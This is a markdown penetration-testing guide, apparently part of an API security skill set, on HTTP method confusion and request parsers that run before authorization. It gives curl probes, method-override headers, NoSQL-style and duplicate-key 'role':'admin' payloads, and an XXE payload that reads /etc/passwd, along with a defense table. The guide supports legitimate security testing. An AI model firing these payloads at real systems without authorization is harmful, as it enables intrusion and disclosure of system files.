# Method Confusion & Pre-Auth Parser Guide

> Companion to `api-security/SKILL.md`. Covers two under-tested API weaknesses: HTTP method confusion and request parsers that run before authorization.
> Grounded in the 2026-12-20 engagement: a PATCH method globally treated as GET and a fastjson pre-parser running before handler authorization.

## 1. Method Confusion

### 1.1 What It Is

The application routes by path but does not enforce the method, or maps an unexpected method to a different handler. Examples:

- `PATCH /api/resource` is handled as `GET /api/resource` — a read endpoint where a write was intended
- `GET /api/admin/delete?id=1` works where only `POST` should
- `X-HTTP-Method-Override: DELETE` changes the effective method
- `HEAD`/`OPTIONS`/`TRACE` reach handlers that assume another method

### 1.2 Test Procedure

```bash
METHODS="GET POST PUT PATCH DELETE HEAD OPTIONS TRACE"
for m in $METHODS; do
  printf "%-8s -> " "$m"
  curl -s -o /dev/null -w "%{http_code} %{size_download}\n" -X "$m" \
       -H "Cookie: session=<low>" https://target/api/resource -d '{}'
done
```

Record the status and response size for each method. A method that returns 200 with data where another returns 403 indicates a routing/auth mismatch.

### 1.3 Method Override Headers

```bash
curl -s -X POST -H "X-HTTP-Method-Override: DELETE" https://target/api/resource
curl -s -X POST -H "X-Method-Override: DELETE" https://target/api/resource
curl -s -X POST -H "_method=DELETE" https://target/api/resource  # form/query variant
```

### 1.4 Exploitation Patterns

| Pattern | Impact |
|---|---|
| `PATCH` → `GET` | Read access where write was intended; state confusion |
| `GET` on a write endpoint | CSRF-friendly state change |
| `HEAD` returns headers only | Bypass response-body filters |
| `OPTIONS` reveals allowed methods | Information disclosure |
| `TRACE` echoes the request | XSS via reflected headers |

## 2. Pre-Auth Parser

### 2.1 What It Is

Many frameworks parse the request body **before** the handler (and therefore before authorization) runs. If the parser is vulnerable or leaks information, an unauthenticated attacker can:

- Trigger parser errors that reveal internal class names or versions
- Exploit deserialization before auth
- Reach business logic that assumes the request is authorized

Example stack:

```
Request → filter chain → argument resolver (JSON/XML) → handler → authorization
```

If the argument resolver runs before authorization, the parser is exposed to unauthenticated input.

### 2.2 Detection

Send malformed payloads and compare responses:

```bash
# Type confusion
curl -s -X POST -H "Content-Type: application/json" \
     -d '{"id":{"$ne":null}}' https://target/api/resource

# Malformed JSON
curl -s -X POST -H "Content-Type: application/json" -d '{"id":' https://target/api/resource

# Unexpected content type
curl -s -X POST -H "Content-Type: application/xml" -d '<root/>' https://target/api/resource
```

Look for:

- Stack traces or class names (`com.alibaba.fastjson`, `java.lang.ClassCastException`)
- Version strings
- Different error messages for valid vs invalid tokens
- A 400/500 that occurs before any 401/403

### 2.3 Type Confusion

```json
{"id": {"$ne": null}}
{"id": ["1", "2"]}
{"id": {"toString": "1"}}
{"id": 1e309}
```

Some parsers coerce types; others throw. A thrown exception that includes internal class names is a finding (information disclosure), even if the exploit does not succeed.

### 2.4 Pre-Auth XXE

If the parser accepts XML before authorization, XXE may be reachable without a session:

```bash
curl -s -X POST -H "Content-Type: application/xml" -d '<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>' https://target/api/resource
```

### 2.5 Parser Differential

Send the same logical payload in different formats and compare:

- JSON vs form-encoded
- JSON with duplicate keys (`{"role":"user","role":"admin"}`)
- JSON with unicode escapes
- JSON with numeric strings vs numbers

If the signature/auth layer parses one way and the business logic parses another, you may get a bypass.

## 3. Why Standard Scanners Miss These

- Scanners usually test only the documented method
- Parser errors are classified as "400 Bad Request" and ignored
- Pre-auth parsing happens before the scanner's auth handling, so the response looks like a generic error

## 4. Defense

| Control | Implementation |
|---|---|
| Method allowlist | Reject undocumented methods at the gateway |
| Auth before parse | Move authorization before argument resolution |
| Safe parser config | Disable autoType, external entities, and polymorphic typing |
| Uniform error handling | No stack traces, class names, or versions |
| Duplicate-key rejection | Reject or normalize duplicate keys |

## 5. Evidence Record

- Method matrix (status + size per method)
- Override header results
- Parser error responses (redacted)
- Any pre-auth data access or state change
- The filter-chain order if known

## 6. Test Cases

See `test-cases.md` TC-G001 through TC-G006.
